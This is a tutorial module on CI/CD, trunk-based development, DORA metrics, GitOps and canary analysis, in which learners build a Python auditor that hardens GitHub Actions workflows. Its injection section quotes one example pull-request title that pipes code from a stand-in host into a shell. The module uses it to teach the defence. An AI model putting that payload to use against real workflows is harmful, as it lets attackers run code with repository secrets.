# CI/CD, GitOps, and Safe Delivery

> **Level:** Intermediate · **Time:** 5-6 hours · **Tested with:** Python 3.13.5 and 3.15.3, PyYAML 6.0.3 (pinned in `requirements.txt`)

## What you will build

You build two tools in Python.

- A workflow auditor (`pipekit`) for GitHub Actions YAML files. It has four groups of rules: pinned actions, least-privilege `permissions`, no long-lived cloud keys, and no untrusted input in scripts.
- A canary analysis function. It compares the error rate and the latency of two sets of samples, and it decides to promote, hold, or roll back.

You also fix a bad workflow file (`workflows/deploy.yml`) until the auditor accepts it.

## What you will learn

- Explain trunk-based development, and the stages of a delivery pipeline.
- Build an artifact one time, and promote the same artifact through all environments.
- Name the five DORA software delivery metrics, and say what each one measures.
- State the four OpenGitOps principles, and compare push and pull delivery.
- Compare blue-green and canary releases, and write a rule that decides a canary.
- Harden a GitHub Actions workflow by the rules of the GitHub security hardening guide.
- Parse YAML with PyYAML, and know its YAML 1.1 behaviour for the key `on`.

## Before you start

Prerequisites (skills):

- You can read a YAML file, and you know what a GitHub Actions workflow is.
- You can write Python functions and dataclasses.
- You know the words commit, branch, pull request, and container image.
- You can run `make` targets in a terminal.

Setup:

1. Install Python 3.13 or newer, and GNU Make.
2. Install the one dependency: `python3 -m pip install -r requirements.txt` (or `make deps`). It installs `PyYAML==6.0.3`.
3. Open a terminal in the module folder. Use `project/` for the exercise and `solution/` for the reference.
4. Run the tests.

```sh
cd project           # or: cd solution
make test            # runs 52 tests
make audit           # runs the auditor on workflows/deploy.yml
make clean
```

The tests need no network, no Docker, and no GitHub account. The fixtures hold fake values only. The 40-character commit hashes in the fixtures are placeholders and do not point to a real commit.

## 1. Words: CI, continuous delivery, continuous deployment

- **Continuous integration (CI)**: developers merge small changes to a shared branch often, and an automatic build and test run checks each change.
- **Continuous delivery**: every change that passes the pipeline can go to production. A person presses the button.
- **Continuous deployment**: every change that passes the pipeline goes to production with no person in the loop.

The Flux documentation uses the same split: delivery means to deliver updates frequently and reliably, and deployment means to release automatically after the tests pass.

The aim of all three is a small batch size. A small change is easy to review, easy to test, easy to roll back, and easy to understand when it fails.

## 2. Trunk-based development

In trunk-based development (TBD), developers work on one shared branch, the trunk (often `main`), and they avoid long-lived branches.

Practices from the trunkbaseddevelopment.com site:

- Commit to the trunk often. The site advises at least once in 24 hours for each developer.
- Run the build and the tests on your own machine before you commit.
- A small team can commit directly to the trunk. A larger team uses short-lived branches and pull requests for review and for CI checks.
- Use feature flags and branch by abstraction for a large change. The code ships turned off.
- Release from the trunk, or cut a short release branch just in time and delete it after the release. Fix bugs forward.

TBD and feature flags work together. The flag separates **deploy** (the code is in production) from **release** (users see the feature).
A long-lived branch has the opposite effect: it grows a large merge, and the large merge is risky.

## 3. Pipeline stages and the immutable artifact

A pipeline is an automatic path from a commit to production. Typical stages:

| Stage | Question | Examples |
|---|---|---|
| Build | does it compile and package? | compile, build a container image |
| Test | does it behave? | unit tests, integration tests |
| Scan | is it safe? | dependency scan, secret scan, static analysis |
| Publish | can we store it? | push the image, with a digest |
| Deploy | does it run? | roll out to staging, then to production |
| Verify | is it healthy? | smoke tests, canary analysis, SLO checks |

The most important rule is: **build one time, and promote the same artifact.** The staging environment and the production environment run the identical image. Only the configuration differs.
If you rebuild for production, you test one thing and ship another thing.

Make the artifact identifiable with its digest (for example `sha256:...`), not with a tag such as `latest`. A tag can move. A digest cannot.
Keep the configuration outside the artifact (environment, mounted files, secret stores). The same rule is factor III of the Twelve-Factor App.

Keep the pipeline fast. A pipeline of 5 minutes gets used on every change. A pipeline of 2 hours gets bypassed. Run tests in parallel and cache dependencies.

## 4. DORA metrics

DORA (DevOps Research and Assessment) is a research programme that studies software delivery. Its guide lists **five** software delivery metrics in two groups.

| Group | Metric | Meaning |
|---|---|---|
| Throughput | Change lead time | time from a commit to version control until the change runs in production |
| Throughput | Deployment frequency | how often deployments happen |
| Throughput | Failed deployment recovery time | time to recover from a failed deployment that needs immediate action |
| Instability | Change fail rate | share of deployments that need immediate action, such as a rollback or a hotfix |
| Instability | Deployment rework rate | share of deployments that are unplanned and caused by a production incident |

The guide page that this module read was last updated on 5 January 2026. It names no report year and no performance tiers. It says that top performers do well on all five metrics. Older material uses four "key metrics". Use the five-metric model of the current page.

How to use the metrics:

- Measure a team, not a person. A metric that ranks people gets gamed.
- Speed and stability go together. Teams that are fast are not less stable.
- Take the data from the pipeline and the incident tool, not from a survey that nobody checks.
- Use the metrics to find a constraint (slow reviews, a flaky test, a manual approval), then fix it.

Small batches help every metric: lead time falls, deployment frequency rises, and a failure has a small blast radius.

## 5. GitOps and the OpenGitOps principles

GitOps is a way to operate a system with Git as the source of truth. OpenGitOps is a vendor-neutral set of principles. The GitOps Working Group maintains it, as part of CNCF TAG App Delivery. The current version is v1.0.0.

| # | Principle | Meaning |
|---|---|---|
| 1 | Declarative | the desired state is described declaratively |
| 2 | Versioned and Immutable | the desired state is stored so that it is immutable and versioned, with a full history |
| 3 | Pulled Automatically | software agents pull the desired state from the source automatically |
| 4 | Continuously Reconciled | agents observe the actual state all the time and try to apply the desired state |

### Push and pull

In **push** delivery, the CI system has credentials for the cluster and runs `kubectl apply` or a similar command. The credential of the cluster sits in the CI system, which is a large target.

In **pull** delivery, an agent inside the cluster watches the Git repository, or an OCI registry, and applies changes. The cluster needs only read access to the repository. No cluster credential leaves the cluster.
The agent also repairs **drift**: if a person changes a live object, the agent changes it back.

| Property | Push from CI | Pull with an agent |
|---|---|---|
| Cluster credential | stored in CI | stays in the cluster |
| Drift | not seen | seen and repaired |
| Audit | the CI log | the Git history |
| Rollback | run the pipeline again | revert the commit |

### Argo CD and Flux

Two open source tools implement pull delivery for Kubernetes.

- **Argo CD** is a declarative GitOps tool and a Kubernetes controller. It compares the live state with the target state in Git. An application that differs is marked `OutOfSync`. Sync can be automatic or manual. It works with Kustomize, Helm, Jsonnet, and plain YAML.
- **Flux** is a set of controllers (the GitOps Toolkit). A source (`GitRepository`, `OCIRepository`, `HelmRepository`, or `Bucket`) says where the state lives. A `Kustomization` is a set of resources that Flux reconciles, by default every five minutes. Changes that you make with `kubectl edit` are "promptly reverted".

Flux can use an OCI registry as the source of truth, with Git as the interface for people ("gitless GitOps").

A typical repository layout has two repositories. The **application repository** holds code, tests, and the pipeline. It builds and publishes an image. The **configuration repository** holds the manifests. The pipeline opens a pull request there that changes the image digest. A merge is the release. This split keeps the audit trail clean and keeps the cluster credential out of CI.

This module does not run Argo CD or Flux. It does not need a cluster.

## 6. Progressive delivery: blue-green and canary

A deploy is a risk. Progressive delivery limits the risk by exposing the new version step by step, and by measuring each step.

**Blue-green.** The old version (blue) and the new version (green) run at the same time. Only blue gets production traffic. You test green. Then you switch all traffic from 0 to 100 percent.
It is simple and gives a fast rollback (switch back). It needs double capacity, and a failure affects all users at once. It works with queue workers and shared resources. A basic canary does not.

**Canary.** A small share of users gets the new version. If the metrics are good, you raise the share, step by step, until the new version replaces the old one. A failure affects few users. Fine traffic splits need an ingress controller or a service mesh.

The Argo Rollouts documentation advises that you start with blue-green, and move to canary when you trust your metrics. It can promote or roll back automatically from the results of a metric provider. Flux uses its Flagger controller for the same job.

### The analysis step

A canary needs a decision rule. Compare the canary with the **baseline**: the current version, with the same traffic at the same time. Do not compare with last week. Traffic changes with the time of day.

The module's rule uses two signals and three results:

| Signal | Hold when | Roll back when |
|---|---|---|
| Error rate (canary minus baseline) | more than 0.005 | more than 0.02 |
| p95 latency (canary divided by baseline) | more than 1.2 | more than 1.5 |

- Not enough data (fewer than 200 requests in the canary or in the baseline): **hold**.
- Any roll back signal: **roll back**. The reasons list also the hold reasons.
- Any hold signal: **hold**, and wait for more data.
- All signals inside the limits: **promote**.

```python
def percentile(values, p):
    if not values:
        raise ValueError("no values")
    ordered = sorted(values)
    rank = max(1, math.ceil(p / 100.0 * len(ordered)))
    return ordered[rank - 1]
```

This is the nearest-rank method. The rank is `ceil(p/100 x n)`. For 100 values and p = 95, the answer is the 95th value in the sorted list.

```python
def decide(baseline, canary, thresholds=Thresholds()):
    if canary.requests < thresholds.min_requests or not canary.latencies_ms:
        return Decision("hold", (f"canary has fewer than {thresholds.min_requests} requests",))
    ...
    if rollback:
        return Decision("rollback", tuple(rollback + hold))
    if hold:
        return Decision("hold", tuple(hold))
    return Decision("promote", ("error rate and latency are within the limits",))
```

Limits of this simple rule. It uses fixed thresholds and a point estimate. It does not test if a difference is statistically real, so it can be noisy for small samples. The minimum of 200 requests reduces this a little.
A production analysis tool uses a statistical test and several metrics. Use this module to learn the shape of the decision: three outcomes, reasons that a person can read, and a default of "hold" when data is missing.

## 7. Hardening GitHub Actions

A workflow runs code with access to secrets and to a token for your repository. An attacker who controls a workflow input can steal both. The GitHub security hardening guide gives the rules. The auditor in this module checks four groups.

### Group 1: pin third-party actions (`GHA-PIN-001`)

A tag such as `v4` can be moved or deleted. A branch such as `main` changes all the time. If the owner is hacked, your next run executes the attacker's code.

The guide says: pin an action to a **full-length commit SHA** from the original repository, not from a fork. Pin to a tag only if you trust the creator. Audit the source of the action. Prefer a workflow lockfile if you have one.

```yaml
- uses: actions/checkout@0123456789abcdef0123456789abcdef01234567
```

The rule treats `./path` (a local action) as safe. A `docker://` reference must have `@sha256:` and 64 hex digits. Add a comment with the version for people, and let Dependabot update the SHA.

### Group 2: least-privilege permissions (`GHA-PERM-001`, `-002`, `-003`)

Each job gets a `GITHUB_TOKEN`. Set its permissions to the least that the job needs. The guide advises that you set the default permission of the token to read-only for repository contents, and then grant more access for each job.

- `GHA-PERM-001`: no `permissions` key at the workflow level or in the job. The token gets the repository default.
- `GHA-PERM-002`: `permissions: write-all`.
- `GHA-PERM-003`: a write scope at the workflow level. Give write scopes to single jobs.

`permissions: {}` gives no access at all and is the safest start. A step that needs more gets it in its own job.

### Group 3: no long-lived cloud keys (`GHA-OIDC-001`)

Do not store a cloud access key in repository secrets. Use OpenID Connect (OIDC). The workflow asks GitHub for a short-lived token. The cloud provider checks the token and gives short-lived cloud access that is valid for one job only.

- The job needs `permissions: id-token: write`. (The page that this module read pointed to the OIDC reference for this setting. Check it there.)
- The token has a `sub` claim that names the repository and the job context, such as an environment. The trust rule in the cloud role checks `sub` and other claims. For repositories that were created after 15 July 2026, the default `sub` uses an immutable format with the owner ID and repository ID.
- Write the trust rule narrow: one repository, one branch or environment.

The auditor finds secret names that contain `ACCESS_KEY`, `CLIENT_SECRET`, `SERVICE_ACCOUNT`, or `CREDENTIALS`. The match is a heuristic. It has false positives and false negatives.

### Group 4: untrusted input (`GHA-INJ-001`, `GHA-INJ-002`)

An expression `${{ ... }}` is replaced with its value **before** the shell sees the script. If the value is a pull request title, the title becomes part of the script.

```yaml
- run: echo "Building ${{ github.event.pull_request.title }}"
```

A title such as `"; curl evil.example | sh; echo "` runs as code. The fix from the guide is an intermediate environment variable:

```yaml
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Building $TITLE"
```

The shell reads `$TITLE` as data. Quote the variable too.

The guide gives the pull request title as its example. The auditor uses a longer list that the author wrote: issue and pull request titles and bodies, comment bodies, branch names (`github.head_ref`), commit messages, and author names. Treat all event fields that a person can type as untrusted.
Also check `actions/github-script`: its `script` input is code, so an expression inside it is an injection.

`GHA-INJ-002` finds a different danger. The trigger `pull_request_target` runs in the context of the base repository, with secrets and a writable token. If the workflow also checks out the code from the pull request, it runs untrusted code with those rights. The guide advises you to avoid `pull_request_target` and `workflow_run` unless the job really needs them, and to never check out untrusted pull request code in them.

Other rules from the guide that the auditor does not check:

- Use environments with required reviewers for secrets of production.
- Do not use self-hosted runners on public repositories. Use ephemeral runners.
- Use CODEOWNERS for `.github/workflows`, so a change to a workflow needs review.
- Use one secret for each value. Do not store a JSON blob as one secret, because the log redaction needs an exact match.
- Use Dependabot, dependency review, code scanning, and OpenSSF Scorecards.

## 8. YAML parsing with PyYAML

`yaml.safe_load` turns a YAML text into dictionaries and lists. Always use `safe_load`. The plain `yaml.load` can build arbitrary Python objects from a document.

PyYAML follows YAML 1.1. In YAML 1.1, the plain words `on`, `off`, `yes`, and `no` are booleans. So this workflow:

```yaml
on:
  push:
```

loads as `{True: {'push': None}}`. The key is the boolean `True`, not the text `"on"`. The function `load_workflow` fixes this: it moves the `True` key to `"on"`.

```python
def load_workflow(text):
    document = yaml.safe_load(text)
    if not isinstance(document, dict):
        raise ValueError("a workflow must be a YAML mapping")
    if True in document and "on" not in document:
        document["on"] = document.pop(True)
    return document
```

The `on` key has three forms: a string (`on: push`), a list (`on: [push, pull_request]`), and a mapping (`on: {push: {...}}`). The helper `triggers` returns a set of event names for all three forms.

The auditor returns a `Finding` for each problem: a rule ID, a severity (`low`, `medium`, or `high`), a location such as `jobs.build.steps[0]`, and a message. The command line prints one line for each finding, and it exits with 1 when a finding reaches the `--fail-on` severity (default `medium`).

```sh
python3 -m pipekit --fail-on high workflows/deploy.yml
```

## Project tasks

Each task matches a `TODO(n)` comment in `project/`.

1. **Load a workflow** (`load_workflow` in `pipekit/audit.py`). Use `yaml.safe_load`. Raise `ValueError` for a non-mapping. Move the `True` key to `"on"`.
2. **Pinning** (`is_pinned`, `check_pinning`). Report `GHA-PIN-001` for steps and for reusable workflow calls.
3. **Permissions** (`check_permissions`). Report `GHA-PERM-001`, `-002`, and `-003`.
4. **Long-lived credentials** (`check_credentials`). Report `GHA-OIDC-001` for workflow, job, and step scopes.
5. **Injection** (`check_injection`). Report `GHA-INJ-001` for each untrusted expression, and `GHA-INJ-002` for the checkout under `pull_request_target`.
6. **Percentile** (`percentile` in `pipekit/canary.py`). Nearest rank.
7. **Error rate** (`error_rate`).
8. **Canary decision** (`decide`). Promote, hold, or roll back, with reasons.
9. **Fix the workflow** (`workflows/deploy.yml`). Edit the file until `make audit` prints nothing and exits with 0. The file starts as a copy of `fixtures/bad.yml`.

Hints:

- Do task 1 first. All audit tests need it.
- The location text is part of the test. Use `jobs.<id>`, `jobs.<id>.steps[<index>]`, and `workflow`.
- For task 9, add `permissions`, replace the expressions with `env` variables, pin the actions, remove `pull_request_target`, and remove the cloud secrets. Do not edit `fixtures/`.
- Check `pipekit/audit.py` for the helper functions `strings`, `_credential_findings`, and `_untrusted_expressions`. They are supplied.

## Run the tests

```sh
cd solution
make test
```

Expected result for `solution/`: `52 passed, 0 failed`. In `project/` at the start, `4 passed, 48 failed`.
The last line of the test output has the form `N passed, M failed`. The exit code is not 0 when a test fails.

## Common mistakes

- Pinning to a tag and calling it "pinned". Only a full commit SHA is fixed.
- Setting `permissions` at the top and forgetting that all jobs inherit it.
- Putting `${{ github.event... }}` directly in `run`. Pass it through `env`.
- Using `pull_request_target` together with a checkout of the pull request code.
- Storing a cloud key in the secrets when OIDC is available.
- Rebuilding the artifact for each environment. Promote the same digest.
- Measuring DORA metrics for people, or without the failed deployments.
- Comparing a canary with last week's data. Use the baseline of the same period.
- A canary rule that promotes when there are no data. Missing data must mean "hold".

## Going further

- Add a rule `GHA-TIMEOUT-001` for a job without `timeout-minutes`.
- Add a rule for `workflow_run` with an artifact download, as the guide advises care there.
- Add an SLO burn rate signal to `decide`, and test it.
- Compute the five DORA metrics from a list of deployments with commit time, deploy time, and an incident flag.
- Optional and NOT RUN here: run the auditor on a real repository with `.github/workflows` files.
- Optional and NOT RUN here: install Argo CD or Flux in a test cluster. This needs a cluster.

## Verification status

- `make test` in `solution/` with Python 3.13.5 and PyYAML 6.0.3: `52 passed, 0 failed`. PASSED.
- `make test` in `project/` with Python 3.13.5: `4 passed, 48 failed`. As expected for the starter.
- `python3 tests/run_tests.py` in `solution/` and `project/` with Python 3.15.3 in the Docker image `python:3.15-slim` (option `--network none`) and the pure-Python files of PyYAML 6.0.3 from the host: `52 passed, 0 failed` and `4 passed, 48 failed`. The `pip install` step inside the container failed because of a TLS error on this network, so the package was mounted instead.
- `diff -r` of the `tests/` folders of `project/` and `solution/`: no difference.
- NOT RUN: a real GitHub Actions run, Argo CD, Flux, Argo Rollouts, and Flagger. The tools are not on the machine.

## Sources

- https://trunkbaseddevelopment.com/ - the definition of trunk-based development, the commit frequency advice, short-lived branches, feature flags, and release branches. (checked 2026-12-16)
- https://dora.dev/guides/dora-metrics/ - the five software delivery metrics, their grouping, and the date of the page (5 January 2026). The report year and performance tiers are NOT given on the page. (checked 2026-12-16)
- https://opengitops.dev/ - the four principles and the version v1.0.0, and the GitOps Working Group in CNCF TAG App Delivery. (checked 2026-12-16)
- https://argo-cd.readthedocs.io/en/stable/ - Argo CD as a declarative GitOps controller, sync, `OutOfSync`, and the supported tools. (checked 2026-12-16)
- https://fluxcd.io/flux/concepts/ - sources, `Kustomization`, the five-minute default, reverting `kubectl` changes, OCI sources, and the delivery and deployment definitions. The CNCF status is NOT confirmed. (checked 2026-12-16)
- https://argo-rollouts.readthedocs.io/en/stable/concepts/ - the blue-green and canary definitions, the advice to start with blue-green, and the metric-based promotion and rollback. (checked 2026-12-16)
- https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions - script injection and the environment variable fix, commit SHA pinning, read-only token default, secrets advice, `pull_request_target` and `workflow_run`, self-hosted runners, CODEOWNERS, and OIDC advice. Only `github.event.pull_request.title` is named as an example context. (checked 2026-12-16)
- https://docs.github.com/en/actions/security-for-github-actions/security-hardening-your-deployments/about-security-hardening-with-openid-connect - short-lived tokens for one job, the `sub` claim, the immutable default format for repositories that were created after 15 July 2026, and cloud trust conditions. The `id-token: write` setting is NOT shown on this page. (checked 2026-12-16)
- https://docs.github.com/en/actions/writing-workflows/choosing-what-your-workflow-does/controlling-permissions-for-github_token - the advice to give the token the least required access. The permission list and `permissions: {}` are NOT confirmed on this page. (checked 2026-12-16)

Not confirmed: the YAML 1.1 behaviour of `on` is from the author's test with PyYAML 6.0.3 on this machine, and not from a PyYAML page. The statement that `permissions: {}` gives no access is general knowledge. Check the workflow syntax reference of GitHub.

Content without a source is the author's own design. This includes the `pipekit` library, the rule IDs, the list of untrusted contexts, the canary thresholds, the tasks, and the tests.
